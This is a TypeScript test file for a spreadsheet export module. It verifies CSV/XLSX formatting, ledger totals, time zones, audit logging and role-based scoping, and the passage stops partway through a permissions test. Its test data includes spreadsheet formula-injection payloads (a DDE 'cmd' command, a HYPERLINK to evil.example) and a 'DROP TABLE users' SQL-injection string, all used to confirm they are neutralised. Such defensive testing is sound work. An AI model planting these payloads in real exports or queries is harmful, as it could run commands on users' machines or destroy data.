import ExcelJS from 'exceljs';
import { beforeAll, describe, expect, it } from 'vitest';
import { collectPages, DATASETS, exportCatalog, MAX_EXPORT_ROWS, runExport, sanitizeCell, tableToCsv, toCsv, toXlsx, type ExportTable } from '@/server/exports';
import { adjustExpense, listExpenses, recordExpense } from '@/server/finance/expenses';
import { listPayments, recordPayment, reversePayment } from '@/server/finance/payments';
import { createDelivery, recordOutcome } from '@/server/logistics/deliveries';
import { listShipments } from '@/server/logistics/shipments';
import { listOrders } from '@/server/orders/service';
import { cashFlowReport, companyPnlReport, employeesReport, receivablesReport, shipmentsReport } from '@/server/reports';
import { setSetting } from '@/server/settings';
import { ctxOf, makeUser, world, type World } from './helpers';
import { buy, categoryId, deliverFully, expense, mkOrder, mkSupplier, receive, shipAndReceive } from './flow-helpers';

// ───────────────────────────── helpers ─────────────────────────────
/** independent RFC-4180 reader (not the application's own parser) */
function parseCsvText(buf: Buffer): string[][] {
  const text = buf.toString('utf8').replace(/^\uFEFF/, '');
  const rows: string[][] = [];
  let row: string[] = [];
  let cur = '';
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"') {
        if (text[i + 1] === '"') {
          cur += '"';
          i++;
        } else quoted = false;
      } else cur += ch;
    } else if (ch === '"') quoted = true;
    else if (ch === ',') {
      row.push(cur);
      cur = '';
    } else if (ch === '\r') continue;
    else if (ch === '\n') {
      row.push(cur);
      rows.push(row);
      row = [];
      cur = '';
    } else cur += ch;
  }
  if (cur || row.length) {
    row.push(cur);
    rows.push(row);
  }
  return rows;
}
/** header + data rows of a dataset export (notes after the blank line are returned separately) */
function readCsv(buf: Buffer) {
  const all = parseCsvText(buf);
  const blank = all.findIndex((r, i) => i > 0 && r.length === 1 && r[0] === '');
  const body = blank === -1 ? all : all.slice(0, blank);
  const notes = blank === -1 ? [] : all.slice(blank + 1).map((r) => r[0]);
  const [headers, ...rows] = body;
  const col = (name: string) => {
    const i = headers.indexOf(name);
    if (i === -1) throw new Error(`no column ${name} in [${headers.join(' | ')}]`);
    return i;
  };
  return { headers, rows, notes, col, pick: (name: string) => rows.map((r) => r[col(name)]) };
}
async function readXlsx(buf: Buffer) {
  const wb = new ExcelJS.Workbook();
  await wb.xlsx.load(buf as any);
  return wb;
}
const sum = (xs: string[]) => xs.reduce((a, b) => a + Number(b || 0), 0);

let w: World;
let supplier: string;
const uaeOrders: Awaited<ReturnType<typeof mkOrder>>[] = [];
let cnOrder: Awaited<ReturnType<typeof mkOrder>>;
let uaeShipment: string;
let cnShipment: string;

beforeAll(async () => {
  w = await world();
  supplier = await mkSupplier(w);
  // same scenario as the report tests: UAE grouped shipment (5 orders) + China individual order, all delivered
  const spec = [['40', '65'], ['100', '140'], ['25', '45'], ['70', '110'], ['50', '85']];
  for (const [i, [, sell]] of spec.entries()) uaeOrders.push(await mkOrder(w, { name: `عميل الإمارات ${i + 1}`, items: [{ qty: 1, sell }], deposit: '10', country: 'AE' }));
  await buy(w, supplier, uaeOrders.map((o, i) => ({ itemId: o.itemIds[0], qty: 1, cost: spec[i][0] })));
  const pkgs: string[] = [];
  for (const o of uaeOrders) pkgs.push((await receive(w, w.wh.ae, [{ itemId: o.itemIds[0], qty: 1 }])).id);
  uaeShipment = (await shipAndReceive(w, { origin: 'AE', packageIds: pkgs, originWh: w.wh.ae })).id;
  await expense(w, w.logistics, { key: 'intl_shipping', amount: '75', owner: 'shipment', shipmentId: uaeShipment });
  await expense(w, w.logistics, { key: 'customs', amount: '10', owner: 'shipment', shipmentId: uaeShipment });
  await expense(w, w.logistics, { key: 'packaging', amount: '5', owner: 'shipment', shipmentId: uaeShipment });
  for (const [i, o] of uaeOrders.entries()) {
    const d = await createDelivery(w.logistics, { courierId: w.ids.courier, items: [{ packageId: pkgs[i], orderItemId: o.itemIds[0], qty: 1 }] });
    await recordOutcome(w.courier, d.id, { allDelivered: true });
  }
  cnOrder = await mkOrder(w, { name: 'عميل الصين', items: [{ qty: 1, sell: '1800', name: 'ماكينة' }], deposit: '600', country: 'CN', method: 'slow', by: w.sales2 });
  await buy(w, supplier, [{ itemId: cnOrder.itemIds[0], qty: 1, cost: '1000' }]);
  const pk = await receive(w, w.wh.cn, [{ itemId: cnOrder.itemIds[0], qty: 1 }], { method: 'slow', weightKg: '40' });
  cnShipment = (await shipAndReceive(w, { origin: 'CN', packageIds: [pk.id], originWh: w.wh.cn, method: 'slow' })).id;
  await expense(w, w.logistics, { key: 'intl_shipping', amount: '195', owner: 'shipment', shipmentId: cnShipment });
  await expense(w, w.logistics, { key: 'customs', amount: '150', owner: 'shipment', shipmentId: cnShipment });
  await expense(w, w.accountant, { key: 'transfer_fees', amount: '54', owner: 'order', orderId: cnOrder.orderId, sliceShipmentId: cnShipment });
  await expense(w, w.accountant, { key: 'domestic_shipping', amount: '80', owner: 'order', orderId: cnOrder.orderId, sliceShipmentId: cnShipment });
  const d = await createDelivery(w.logistics, { courierId: w.ids.courier, items: [{ packageId: pk.id, orderItemId: cnOrder.itemIds[0], qty: 1 }] });
  await recordOutcome(w.courier, d.id, { allDelivered: true });
}, 240_000);

// ───────────────────────────── formula injection ─────────────────────────────
describe('cell sanitising (formula injection)', () => {
  const payloads = ["=cmd|' /C calc'!A0", '=HYPERLINK("http://evil.example","x")', '+1+1', '-2+3', '@SUM(1,1)', '\t=1+1', '\r=1+1', ' =1+1', '\u00A0@x', '\u0001=1+1', '-', '+cmd|x', '= 1'];

  it('prefixes every text that a spreadsheet could execute, and nothing else', () => {
    for (const p of payloads) {
      const out = sanitizeCell(p) as string;
      expect(out.startsWith("'"), JSON.stringify(p)).toBe(true);
      expect(out).not.toMatch(/[\u0000-\u0008\u000B\u000C\u000E-\u001F]/);
    }
    for (const safe of ['عادي', 'a=b', 'ORD-1', '12', '', 'x-y', '#note', "'quoted"]) expect(sanitizeCell(safe)).toBe(safe);
  });

  it('never touches numbers, dates, booleans or null (a negative amount stays a negative number)', () => {
    const d = new Date();
    expect(sanitizeCell(-5)).toBe(-5);
    expect(sanitizeCell(0)).toBe(0);
    expect(sanitizeCell(d)).toBe(d);
    expect(sanitizeCell(true)).toBe(true);
    expect(sanitizeCell(null)).toBeNull();
  });

  it('a phone is exempt only when it is a strict E.164 number in a declared phone column', () => {
    expect(sanitizeCell('+971501234567', { phone: true })).toBe('+971501234567');
    expect(sanitizeCell('+971501234567')).toBe("'+971501234567");
    for (const bad of ["+1+cmd|' /C calc'!A0", '+97150 1234567', '+971501234567=', '+9715012345678901', '+12345', '=+971501234567']) expect((sanitizeCell(bad, { phone: true }) as string).startsWith("'"), bad).toBe(true);
  });
});

// ───────────────────────────── file formats ─────────────────────────────
describe('CSV and XLSX writers', () => {
  const instant = new Date('2026-11-30T20:30:00Z'); // 23:30 Damascus (+3), 00:30 next day Dubai (+4), 04:30 next day Shanghai (+8)
  const table: ExportTable = {
    title: 'اختبار/تنسيق:[x]',
    headers: ['الاسم', 'ملاحظة', 'الهاتف', 'المبلغ', 'العدد', 'مؤكد', 'التاريخ', 'يوم'],
    money: [3],
    counts: [4],
    phones: [2],
    rows: [
      ['علي, "الغالي"', 'سطر 1\nسطر 2', '+971501234567', 1234.5, 3, true, instant, '2026-11-30'],
      ["=cmd|' /C calc'!A0", '@SUM(1,1)', "+1+cmd|' /C calc'!A0", -20, 0, false, null, null],
      ['\u0001خفي', '-2+3', '+963933000111', 0.1 + 0.2, 7, true, new Date('invalid'), '2026-12-01'],
    ],
    notes: ['الفترة: 2026-11-01 → 2026-11-30', 'ملاحظة, بفاصلة'],
  };

  it('CSV: UTF-8 BOM, CRLF, RFC-4180 quoting, 2-decimals money, company-time dates, "# " notes after a blank line', () => {
    const buf = toCsv(table, 'Asia/Damascus');
    expect([...buf.subarray(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    const text = buf.toString('utf8');
    expect(text.endsWith('\r\n')).toBe(true);
    expect(text.replace(/\r\n/g, '').includes('\n')).toBe(true); // the only bare LF is the one inside the quoted cell
    const rows = parseCsvText(buf);
    expect(rows[0]).toEqual(table.headers);
    expect(rows[1]).toEqual(['علي, "الغالي"', 'سطر 1\nسطر 2', "'+971501234567", '1234.50', '3', 'نعم', '2026-11-30 23:30', '2026-11-30']);
    // injection payloads are neutralised in the CSV as well
    expect(rows[2][0]).toBe("'=cmd|' /C calc'!A0");
    expect(rows[2][1]).toBe("'@SUM(1,1)");
    expect(rows[2][2].startsWith("'+1+cmd")).toBe(true);
    expect(rows[2][3]).toBe('-20.00');
    expect(rows[2][5]).toBe('لا');
    expect(rows[2][6]).toBe('');
    expect(rows[3][0]).toBe('خفي'); // control character removed
    expect(rows[3][1]).toBe("'-2+3");
    expect(rows[3][3]).toBe('0.30'); // floating-point noise never reaches the file
    expect(rows[3][6]).toBe(''); // an invalid Date is blank, not "NaN"
    expect(rows[4]).toEqual(['']); // blank separator
    expect(rows[5]).toEqual(['# الفترة: 2026-11-01 → 2026-11-30']);
    expect(rows[6]).toEqual(['# ملاحظة, بفاصلة']);
  });

  it('the same instant is written in the time zone the company uses (Damascus, Dubai, Shanghai)', () => {
    const at = (tz: string) => parseCsvText(toCsv(table, tz))[1][6];
    expect(at('Asia/Damascus')).toBe('2026-11-30 23:30');
    expect(at('Asia/Dubai')).toBe('2026-12-01 00:30');
    expect(at('Asia/Shanghai')).toBe('2026-12-01 04:30');
  });

  it('XLSX opens, is right-to-left with a frozen styled header, real numbers and real dates, and has no formula cells', async () => {
    const wb = await readXlsx(await toXlsx(table, 'Asia/Dubai'));
    const ws = wb.worksheets[0];
    expect(ws.name.length).toBeGreaterThan(0);
    expect(ws.name).not.toMatch(/[\\/?*[\]:]/); // characters Excel forbids in a sheet name were replaced
    expect(ws.views[0]).toMatchObject({ rightToLeft: true, state: 'frozen', ySplit: 1 });
    expect(ws.getRow(1).getCell(1).value).toBe('الاسم');
    expect(ws.getRow(1).getCell(1).font?.bold).toBe(true);
    // numbers stay numbers (a negative amount is NOT turned into text), formats by column kind
    const money = ws.getRow(2).getCell(4);
    expect(typeof money.value).toBe('number');
    expect(money.value).toBe(1234.5);
    expect(money.numFmt).toBe('#,##0.00');
    expect(ws.getRow(3).getCell(4).value).toBe(-20);
    expect(ws.getRow(2).getCell(5).numFmt).toBe('#,##0');
    // a real date cell holding the company's wall-clock time
    const when = ws.getRow(2).getCell(7).value as Date;
    expect(when).toBeInstanceOf(Date);
    expect(when.toISOString().slice(0, 16)).toBe('2026-12-01T00:30');
    expect(ws.getRow(2).getCell(7).numFmt).toBe('yyyy-mm-dd hh:mm');
    // text: injection neutralised, nothing is a formula
    expect(ws.getRow(3).getCell(1).value).toBe("'=cmd|' /C calc'!A0");
    expect(ws.getRow(3).getCell(2).value).toBe("'@SUM(1,1)");
    expect(ws.getRow(4).getCell(1).value).toBe('خفي');
    expect(ws.getRow(4).getCell(2).value).toBe("'-2+3");
    ws.eachRow((row) => row.eachCell((c) => expect(typeof c.value === 'object' && c.value !== null && 'formula' in (c.value as object), `${c.address}`).toBe(false)));
    // phone column: a strict E.164 number is kept readable, a malicious "phone" is still neutralised
    expect(ws.getRow(2).getCell(3).value).toBe('+971501234567');
    expect((ws.getRow(3).getCell(3).value as string).startsWith("'")).toBe(true);
    expect(ws.getRow(4).getCell(3).value).toBe('+963933000111');
    // notes after the data
    const last = ws.lastRow!;
    expect(String(last.getCell(1).value)).toBe('ملاحظة, بفاصلة');
  });

  it('an empty table is still a valid file with its header', async () => {
    const empty: ExportTable = { title: 'فارغ', headers: ['أ', 'ب'], rows: [] };
    expect(parseCsvText(toCsv(empty))).toEqual([['أ', 'ب']]);
    const ws = (await readXlsx(await toXlsx(empty))).worksheets[0];
    expect(ws.rowCount).toBe(1);
  });

  it('tableToCsv (the import error report) applies the same protection', () => {
    const rows = parseCsvText(tableToCsv(['الصف', 'الخطأ'], [[3, '=HYPERLINK("x")'], [4, 'عادي']]));
    expect(rows).toEqual([['الصف', 'الخطأ'], ['3', `'=HYPERLINK("x")`], ['4', 'عادي']]);
  });

  it('collectPages stops at the cap, reports truncation, and never loops forever', async () => {
    const pager = (total: number, size: number) => async (page: number) => {
      const start = (page - 1) * size;
      const rows = Array.from({ length: Math.max(0, Math.min(size, total - start)) }, (_, i) => start + i);
      return { rows, total, pages: Math.max(Math.ceil(total / size), 1) };
    };
    const all = await collectPages(pager(450, 200), 1000);
    expect(all.rows).toHaveLength(450);
    expect(all.truncated).toBe(false);
    const capped = await collectPages(pager(450, 200), 300);
    expect(capped.rows).toHaveLength(300);
    expect(capped.total).toBe(450);
    expect(capped.truncated).toBe(true);
    const none = await collectPages(pager(0, 200));
    expect(none).toEqual({ rows: [], total: 0, truncated: false });
    expect(MAX_EXPORT_ROWS).toBe(50_000);
  });
});

// ───────────────────────────── datasets = what the screens show ─────────────────────────────
describe('datasets are built from the same services as the screens', () => {
  it('orders: one row per order, identical to the list (status labels, money, phone, dates) — CSV and XLSX agree', async () => {
    const list = await listOrders(w.admin, { pageSize: 200 });
    expect(list.total).toBe(6);
    const csv = await runExport(w.admin, 'orders', 'csv');
    expect(csv.filename).toMatch(/^orders-\d{4}-\d{2}-\d{2}\.csv$/);
    expect(csv.contentType).toBe('text/csv; charset=utf-8');
    expect(csv.rows).toBe(6);
    const t = readCsv(csv.buffer);
    expect(t.pick('رقم الطلب').sort()).toEqual(list.rows.map((r) => r.ref).sort());
    for (const r of list.rows) {
      const row = t.rows[t.pick('رقم الطلب').indexOf(r.ref)];
      expect(row[t.col('العميل')]).toBe(r.customer.name);
      expect(row[t.col('الهاتف')]).toBe(`'${r.customer.phone}`); // CSV keeps a leading apostrophe on phones so Excel keeps them as text
      expect(row[t.col('قيمة الطلب')]).toBe(Number(r.netValue).toFixed(2));
      expect(row[t.col('المدفوع')]).toBe(Number(r.paid).toFixed(2));
      expect(row[t.col('المتبقي')]).toBe(Number(r.remaining).toFixed(2));
      expect(row[t.col('الحالة')]).toBe('تم التسليم');
    }
    const xl = await runExport(w.admin, 'orders', 'xlsx');
    expect(xl.contentType).toBe('application/vnd.openxmlformats-officedocument.spreadsheetml.sheet');
    const ws = (await readXlsx(xl.buffer)).worksheets[0];
    expect(ws.rowCount).toBe(7);
    const refs: string[] = [];
    ws.eachRow((row, n) => n > 1 && refs.push(String(row.getCell(1).value)));
    expect(refs.sort()).toEqual(list.rows.map((r) => r.ref).sort());
    expect(ws.getRow(2).getCell(3).value).toMatch(/^\+\d+$/); // phone readable in XLSX
    expect(typeof ws.getRow(2).getCell(10).value).toBe('number');
  });

  it('payments: signed effect on the balance, reversal entries negative, totals equal the ledger', async () => {
    const dep = (await listPayments(w.admin, { pageSize: 200 })).rows.find((p: any) => p.order_ref === uaeOrders[0].ref)!;
    await reversePayment(w.admin, dep.id, 'اختبار التصدير: عكس دفعة');
    const list = await listPayments(w.admin, { pageSize: 200 });
    const t = readCsv((await runExport(w.admin, 'payments', 'csv')).buffer);
    expect(t.rows).toHaveLength(list.total);
    expect(t.pick('القيد').filter((x) => x === 'قيد عكسي')).toHaveLength(1);
    const reversal = t.rows.find((r) => r[t.col('القيد')] === 'قيد عكسي')!;
    expect(reversal[t.col('الطلب')]).toBe(uaeOrders[0].ref);
    expect(Number(reversal[t.col('الأثر على الرصيد (USD)')])).toBe(-10);
    expect(Number(reversal[t.col('المكافئ (USD)')])).toBe(10); // the entry itself is positive; its effect is negative
    const dbSum = Number((await w.db.query<{ s: string }>('SELECT SUM(usd_amount * effect_sign)::text AS s FROM payments')).rows[0].s);
    expect(sum(t.pick('الأثر على الرصيد (USD)'))).toBeCloseTo(dbSum, 2);
    expect(dbSum).toBe(5 * 10 + 600 - 10); // five 10$ deposits + the 600 China deposit; the reversal entry takes one 10$ back
  });

  it('expenses: totals equal the ledger and adjustments are signed rows with their reason', async () => {
    const pack = (await listExpenses(w.admin, { pageSize: 200 })).rows.find((e: any) => e.category && e.owner_type === 'shipment' && Number(e.amount) === 5)!;
    await adjustExpense(w.accountant, pack.id, { amount: '-2', reason: 'خصم من الناقل' });
    const list = await listExpenses(w.admin, { pageSize: 200 });
    const t = readCsv((await runExport(w.admin, 'expenses', 'csv')).buffer);
    expect(t.rows).toHaveLength(list.total);
    const adj = t.rows.filter((r) => r[t.col('النوع')] === 'قيد تعديل');
    expect(adj).toHaveLength(1);
    expect(Number(adj[0][t.col('المبلغ')])).toBe(-2);
    expect(adj[0][t.col('سبب التعديل')]).toBe('خصم من الناقل');
    expect(t.pick('التاريخ').every((d) => /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}$/.test(d))).toBe(true);
    const dbSum = Number((await w.db.query<{ s: string }>("SELECT SUM(usd_amount)::text AS s FROM expenses WHERE status <> 'void'")).rows[0].s);
    expect(sum(t.pick('المكافئ (USD)'))).toBeCloseTo(dbSum, 2);
    expect(dbSum).toBe(75 + 10 + 5 + 195 + 150 + 54 + 80 - 2);
  });

  it('shipments: both shipments with their labels, same count as the screen', async () => {
    const list = await listShipments(w.admin, { pageSize: 200 });
    const t = readCsv((await runExport(w.admin, 'shipments', 'csv')).buffer);
    expect(t.rows).toHaveLength(list.total);
    expect(t.pick('الرقم').sort()).toEqual(list.rows.map((s: any) => s.ref).sort());
    expect(t.pick('بلد المنشأ').sort()).toEqual(['AE', 'CN']);
    expect(t.pick('الشحن').sort()).toEqual(['بطيء', 'سريع']);
    expect(t.rows.find((r) => r[t.col('بلد المنشأ')] === 'AE')![t.col('توزيع التكاليف')]).toBe('مجمّعة');
    expect(t.rows.find((r) => r[t.col('بلد المنشأ')] === 'CN')![t.col('توزيع التكاليف')]).toBe('مستقلة');
    expect(t.pick('الطرود').map(Number).sort()).toEqual([1, 5]);
  });

  it('customers: names, phones and counts of the screen', async () => {
    const t = readCsv((await runExport(w.admin, 'customers', 'csv')).buffer);
    expect(t.rows).toHaveLength(6);
    expect(t.pick('الاسم')).toContain('عميل الصين');
    expect(t.pick('عدد الطلبات').every((n) => n === '1')).toBe(true);
    expect(t.pick('التصنيف').every((c) => c === 'فرد')).toBe(true);
  });
});

describe('report exports carry the report figures, their basis and their provisional state', () => {
  it('company P&L equals the report and the acceptance numbers; provisional flags are written out', async () => {
    const rep = await companyPnlReport(w.admin, {});
    const t = readCsv((await runExport(w.admin, 'report.pnl', 'csv')).buffer);
    const v = (name: string) => t.rows.find((r) => r[0] === name)![1];
    expect(v('المبيعات المعترف بها')).toBe('2245.00');
    expect(v('تكلفة الشراء')).toBe('1285.00');
    expect(v('الربح الإجمالي')).toBe('960.00');
    expect(v('المصاريف المباشرة (طلب/شحنة)')).toBe('567.00'); // 569 − the 2$ packaging adjustment made above
    expect(v('الربح بعد العمولات')).toBe(rep.profitAfterCommissionUsd);
    expect(v('صافي الربح')).toBe(rep.netProfitUsd);
    expect(t.rows.find((r) => r[0] === 'الربح الإجمالي')![3]).toBe('المبيعات − تكلفة الشراء');
    expect(t.rows.every((r) => r[3].length > 0)).toBe(true); // every line states how it is computed
    expect(t.notes.some((n) => n.startsWith('# الفترة:'))).toBe(true);
    expect(t.notes.some((n) => n.includes('الأرقام مؤقتة'))).toBe(true);
    expect(t.notes.some((n) => n.includes('الطلبات المسلّمة في الفترة: 6'))).toBe(true);
  });

  it('shipments report: shared vs individual costs stay separate and the file says it is independent of company profit', async () => {
    const rep = await shipmentsReport(w.admin, {});
    const t = readCsv((await runExport(w.admin, 'report.shipments', 'csv')).buffer);
    expect(t.rows).toHaveLength(rep.total);
    const uae = t.rows.find((r) => r[t.col('المنشأ')] === 'AE')!;
    expect(uae[t.col('المبيعات')]).toBe('445.00');
    expect(uae[t.col('المشتريات')]).toBe('285.00');
    expect(uae[t.col('الربح الإجمالي')]).toBe('160.00');
    expect(uae[t.col('تكاليف مشتركة')]).toBe('88.00'); // 90 − the 2$ adjustment
    expect(uae[t.col('تكاليف فردية')]).toBe('0.00');
    const cn = t.rows.find((r) => r[t.col('المنشأ')] === 'CN')!;
    expect(cn[t.col('الربح الإجمالي')]).toBe('800.00');
    expect(cn[t.col('تكاليف مشتركة')]).toBe('345.00');
    expect(cn[t.col('تكاليف فردية')]).toBe('134.00');
    expect(t.notes.some((n) => n.includes('لا يُجمع مع ربح الشركة'))).toBe(true);
  });

  it('employees, customers, expenses by category, cash flow and receivables match their services', async () => {
    const emp = await employeesReport(w.admin, {});
    const te = readCsv((await runExport(w.admin, 'report.employees', 'csv')).buffer);
    expect(te.rows).toHaveLength(emp.rows.length);
    expect(te.rows.map((r) => r[0]).sort()).toEqual(emp.rows.map((r) => r.name).sort());
    expect(Number(te.rows.find((r) => r[0] === 'sales2')![te.col('المبيعات (USD)')])).toBe(1800);

    const tc = readCsv((await runExport(w.admin, 'report.customers', 'csv')).buffer);
    const item = (name: string) => tc.rows.find((r) => r[1] === name)![2];
    expect(item('عملاء نشطون في الفترة')).toBe('6');
    expect(item('عملاء جدد')).toBe('6');
    expect(item('عملاء متكررون')).toBe('0');
    expect(tc.rows.filter((r) => r[0] === 'أفضل العملاء')).toHaveLength(6);

    const tx = readCsv((await runExport(w.admin, 'report.expenses', 'csv')).buffer);
    expect(sum(tx.pick('معتمد (USD)'))).toBeCloseTo(75 + 10 + 5 + 195 + 150 + 54 + 80 - 2, 2);

    const cf = await cashFlowReport(w.admin, {});
    const tf = readCsv((await runExport(w.admin, 'report.cashflow', 'csv')).buffer);
    expect(tf.rows).toHaveLength(cf.lines.length);
    expect(sum(tf.pick('الصافي'))).toBeCloseTo(Number(cf.totals.netUsd), 2);
    expect(tf.notes.some((n) => n.includes('بانتظار الاعتماد'))).toBe(true);

    const rc = await receivablesReport(w.admin, { limit: 1000 });
    const tr = readCsv((await runExport(w.admin, 'report.receivables', 'csv')).buffer);
    expect(tr.rows.filter((r) => r[0] === 'عميل')).toHaveLength(rc.customers.rows.length);
    expect(tr.rows.filter((r) => r[0] === 'مورد')).toHaveLength(rc.suppliers.rows.length);
    expect(sum(tr.rows.filter((r) => r[0] === 'عميل').map((r) => r[4]))).toBeCloseTo(Number(rc.customers.totalUsd), 2);
  });

  it('every dataset can be produced as CSV and as XLSX by the admin', async () => {
    for (const d of DATASETS) {
      const csv = await runExport(w.admin, d.key, 'csv');
      const xl = await runExport(w.admin, d.key, 'xlsx');
      expect(csv.rows, d.key).toBe(xl.rows);
      const ws = (await readXlsx(xl.buffer)).worksheets[0];
      expect(ws.getRow(1).cellCount, d.key).toBe(readCsv(csv.buffer).headers.length);
    }
  });
});

// ───────────────────────────── time zone, filters, audit, errors ─────────────────────────────
describe('company time zone, filters, audit trail and errors', () => {
  it('timestamps follow the company time zone setting', async () => {
    const paidAt = (await w.db.query<{ p: Date }>('SELECT paid_at AS p FROM payments ORDER BY paid_at, id LIMIT 1')).rows[0].p;
    const expected = (tz: string) => new Intl.DateTimeFormat('sv-SE', { timeZone: tz, dateStyle: 'short', timeStyle: 'short' }).format(paidAt).replace(/\s+/g, ' ');
    const firstRow = async () => readCsv((await runExport(w.admin, 'payments', 'csv', { sort: 'paid', dir: 'asc' })).buffer).rows[0][0];
    await setSetting(w.admin, 'locale.default_timezone', 'Asia/Damascus', 'اختبار');
    expect(await firstRow()).toBe(expected('Asia/Damascus'));
    await setSetting(w.admin, 'locale.default_timezone', 'Asia/Shanghai', 'اختبار');
    expect(await firstRow()).toBe(expected('Asia/Shanghai'));
    await setSetting(w.admin, 'locale.default_timezone', 'Asia/Damascus', 'اختبار');
  });

  it('filters reach the service; unknown or hostile keys are ignored and never widen or break the export', async () => {
    const mine = readCsv((await runExport(w.admin, 'orders', 'csv', { salesId: w.ids.sales2 })).buffer);
    expect(mine.rows).toHaveLength(1);
    expect(mine.rows[0][mine.col('الموظف')]).toBe('sales2');
    const q = readCsv((await runExport(w.admin, 'orders', 'csv', { q: 'الصين' })).buffer);
    expect(q.rows).toHaveLength(1);
    const status = readCsv((await runExport(w.admin, 'orders', 'csv', { status: 'confirmed' })).buffer);
    expect(status.rows).toHaveLength(0);
    // the exporter owns paging; includeDrafts / pageSize / SQL in sort are not honoured
    const hostile = readCsv((await runExport(w.admin, 'orders', 'csv', { includeDrafts: true, pageSize: 1, page: 9, sort: 'created; DROP TABLE users', dir: 'desc;--', evil: 1, openExceptions: 'false' })).buffer);
    expect(hostile.rows).toHaveLength(6);
    expect(Number((await w.db.query<{ n: number }>('SELECT count(*)::int AS n FROM users')).rows[0].n)).toBeGreaterThan(5);
    // report filters
    const cn = readCsv((await runExport(w.admin, 'report.pnl', 'csv', { country: 'CN' })).buffer);
    expect(cn.rows.find((r) => r[0] === 'المبيعات المعترف بها')![1]).toBe('1800.00');
    const emp = readCsv((await runExport(w.admin, 'report.employees', 'csv', { salesId: w.ids.sales2 })).buffer);
    expect(emp.rows).toHaveLength(1);
    await expect(runExport(w.admin, 'report.pnl', 'csv', { country: 'XX1' })).rejects.toMatchObject({ code: 'INVALID_COUNTRY', status: 400 });
    await expect(runExport(w.admin, 'report.pnl', 'csv', { service: 'bogus' })).rejects.toMatchObject({ status: 400 });
    await expect(runExport(w.admin, 'report.pnl', 'csv', { from: 'garbage' })).rejects.toMatchObject({ status: 400 });
  });

  it('every export is written to the audit log with its dataset, format, row count and filters', async () => {
    const before = (await w.db.query<{ n: number }>("SELECT count(*)::int AS n FROM audit_logs WHERE action = 'export.run'")).rows[0].n;
    await runExport(w.admin, 'orders', 'xlsx', { q: 'الصين', salesId: w.ids.sales2, longText: 'x'.repeat(500) });
    const rows = (await w.db.query<any>("SELECT actor_id, actor_name, entity_type, after FROM audit_logs WHERE action = 'export.run' ORDER BY id DESC")).rows;
    expect(rows.length).toBe(before + 1);
    expect(rows[0]).toMatchObject({ actor_id: w.ids.admin, actor_name: 'admin', entity_type: 'export' });
    expect(rows[0].after).toMatchObject({ dataset: 'orders', format: 'xlsx', rows: 1, filters: { q: 'الصين', salesId: w.ids.sales2 } });
    expect(String(rows[0].after.filters.longText).length).toBe(120);
  });

  it('refuses unknown datasets and formats; a failed export leaves no audit row', async () => {
    const n = async () => (await w.db.query<{ n: number }>("SELECT count(*)::int AS n FROM audit_logs WHERE action = 'export.run'")).rows[0].n;
    const before = await n();
    await expect(runExport(w.admin, 'users', 'csv')).rejects.toMatchObject({ code: 'UNKNOWN_DATASET', status: 400 });
    await expect(runExport(w.admin, 'orders', 'docx' as any)).rejects.toMatchObject({ code: 'INVALID_FORMAT', status: 400 });
    await expect(runExport(w.admin, 'report.pnl', 'csv', { country: 'zz' })).rejects.toBeDefined();
    expect(await n()).toBe(before);
  });
});

// ───────────────────────────── permissions ─────────────────────────────
describe('permissions: an export never shows more than the screen', () => {
  let p: World;
  let own: Awaited<ReturnType<typeof mkOrder>>;
  let others: Awaited<ReturnType<typeof mkOrder>>;
  const ctxFor = async (name: string, roles: string[], permissions: string[] = []) => ctxOf(p.db, await makeUser(p.db, name, roles, { permissions }));

  beforeAll(async () => {
    p = await world();
    own = await mkOrder(p, { name: 'عميل موظف المبيعات', items: [{ qty: 1, sell: '70' }], deposit: '20', by: p.sales });
    others = await mkOrder(p, { name: 'عميل موظف آخر', items: [{ qty: 2, sell: '30' }], deposit: '0', by: p.sales2 });
  }, 120_000);

  it('without exports.run nobody exports anything, whatever else they can see', async () => {
    for (const ctx of [p.sales, p.warehouse, p.courier, p.purchasing]) {
      expect(exportCatalog(ctx)).toEqual([]);
      await expect(runExport(ctx, 'orders', 'csv')).rejects.toMatchObject({ status: 403 });
    }
    expect(exportCatalog(p.admin).map((d) => d.key)).toEqual(DATASETS.map((d) => d.key));
    expect(exportCatalog(p.accountant).map((d) => d.key)).toEqual(DATASETS.map((d) => d.key));
  });

  it('a salesperson allowed to export gets only their own orders, and only the datasets their role can already open', async () => {
    const s = await ctxFor('sales_export', ['sales'], ['exports.run']);
    expect(exportCatalog(s).map((d) => d.key).sort()).toEqual(['customers', 'orders', 'payments', 'report.employees'].sort());
    const t = readCsv((await runExport(s, 'orders', 'csv')).buffer);
    expect(t.rows).toHaveLength(0); // sales_export has no orders of their own yet
    const mine = await mkOrder(p, { name: 'طلبي', items: [{ qty: 1, sell: '55' }], deposit: '5', by: s });
    const t2 = readCsv((await runExport(s, 'orders', 'csv')).buffer);
    expect(t2.pick('رقم الطلب')).toEqual([mine.ref]);
    expect(t2.headers).not.toContain('التكلفة');
    expect(t2.headers.join('|')).not.toMatch(/ربح|تكلفة|عمولة|مورد/);
    // payments are limited by order visibility too
    const pay = readCsv((await runExport(s, 'payments', 'csv')).buffer);
    expect(pay.pick('الطلب')).toEqual([mine.ref]);
    for (const key of ['expenses', 'shipments', 'report.pnl', 'report.shipments', 'report.expenses', 'report.cashflow', 'report.receivables']) {
      await expect(runExport(s, key, 'csv'), key).rejects.toMatchObject({ status: 403 });
    }
    // the employees report shows only their own line
    const emp = readCsv((await runExport(s, 'report.employees', 'csv')).buffer);
    expect(emp.rows.map((r) => r[0])).toEqual(['sales_export']);
  });

  it('own-orders scope applies to a salesperson with two orders: the colleague\'s orders never appear', async () => {
    const s = await ctxFor('sales_scope', ['sales'], ['exports.run']);
    const a = await mkOrder(p, { name: 'ع1', items: [{ qty: 1, sell: '10' }], by: s });
    const b = await mkOrder(p, { name: 'ع2', items: [{ qty: 1, sell: '20' }], by: s });
    const t = readCsv((await runExport(s, 'orders', 'csv')).buffer);
    expect(t.pick('رقم الطلب').sort()).toEqual([a.ref, b.ref].sort());
    expect(t.pick('رقم الطلب')).not.toContain(own.ref);
    expect(t.pick('رقم الطلب')).not.toContain(others.ref);
  });

  it('without customers.view the phone column is empty and the customers dataset is refused; without orders.view_prices no money columns exist', async () => {
    const viewer = await ctxFor('orders_viewer', [], ['orders.view_all', 'exports.run']);
    expect(exportCatalog(viewer).map((d) => d.key)).toEqual(['orders']);
